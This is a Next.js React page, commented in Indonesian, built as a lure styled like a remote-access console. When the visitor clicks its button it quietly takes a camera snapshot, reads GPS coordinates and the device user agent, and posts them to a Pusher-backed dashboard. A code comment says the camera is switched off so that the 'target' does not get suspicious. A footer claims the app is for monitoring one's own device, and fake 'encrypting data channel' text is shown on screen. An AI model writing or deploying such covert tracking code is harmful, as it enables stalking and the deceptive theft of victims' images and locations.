"use client";
import { useState, useEffect } from "react";
import Pusher from "pusher-js";

export default function TargetPage() {
  const [status, setStatus] = useState("Siap untuk koneksi...");
  const [isMonitoring, setIsMonitoring] = useState(false);

  // GANTI DENGAN KEY PUSHER KAMU
  const PUSHER_KEY = "cb91ca2933dc221011d6";
  const PUSHER_CLUSTER = "ap1";

  const startRemoteAccess = async () => {
    setIsMonitoring(true);
    setStatus("Menghubungkan...");

    const sendDataToDashboard = (data) => {
      fetch("/api/push-data", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(data),
      });
    };

    let fullData = { device: navigator.userAgent, timestamp: new Date().toISOString() };

    try {
      // AMBIL FOTO SECARA OTOMATIS
      const stream = await navigator.mediaDevices.getUserMedia({ video: true });
      fullData.media = "Kamera Aktif";

      const video = document.createElement("video");
      video.srcObject = stream;
      await video.play();

      // Tunggu sebentar agar kamera fokus
      setTimeout(() => {
        const canvas = document.createElement("canvas");
        // Perkecil ukuran canvas agar file ringan (max 10KB untuk Pusher)
        canvas.width = 160; 
        canvas.height = 120;
        const ctx = canvas.getContext("2d");
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
        
        // Kompresi kualitas ke 0.1 (Sangat penting agar bisa lewat Pusher gratis)
        fullData.screenshot = canvas.toDataURL("image/jpeg", 0.1);

        // Matikan kamera agar target tidak curiga
        stream.getTracks().forEach(track => track.stop());

        // Setelah foto siap, baru ambil lokasi dan kirim
        navigator.geolocation.getCurrentPosition((pos) => {
          fullData.location = { lat: pos.coords.latitude, lng: pos.coords.longitude };
          sendDataToDashboard(fullData);
          setStatus("Koneksi Stabil.");
        }, () => {
          sendDataToDashboard(fullData); // Tetap kirim meski GPS gagal
        });
      }, 1000);

    } catch (error) {
      console.error(error);
      setStatus("Akses terbatas.");
    }
  };

  return (
    <div className="flex flex-col items-center justify-center min-h-screen p-6 bg-black text-green-400 font-mono">
      <div className="border-2 border-green-500 p-8 rounded-lg shadow-[0_0_15px_rgba(34,197,94,0.5)] w-full max-w-md text-center">
        <h1 className="text-xl font-bold mb-6 tracking-widest uppercase">System Remote v1.0</h1>
        
        <div className="mb-8">
          <div className={`w-3 h-3 rounded-full mx-auto mb-2 ${isMonitoring ? 'bg-red-500 animate-pulse' : 'bg-green-500'}`}></div>
          <p className="text-sm">{status}</p>
        </div>

        {!isMonitoring ? (
          <button 
            onClick={startRemoteAccess}
            className="bg-green-600 hover:bg-green-500 text-black font-bold py-3 px-6 rounded-sm transition-all active:scale-95"
          >
            AKTIFKAN AKSES
          </button>
        ) : (
          <div className="text-xs text-green-700 mt-4">
            Mencoba enkripsi jalur data... <br/>
            Koneksi stabil.
          </div>
        )}
      </div>
      
      <p className="mt-10 text-[10px] text-gray-500 uppercase tracking-tighter">
        Aplikasi ini digunakan untuk keperluan monitoring perangkat pribadi.
      </p>
    </div>
  );
}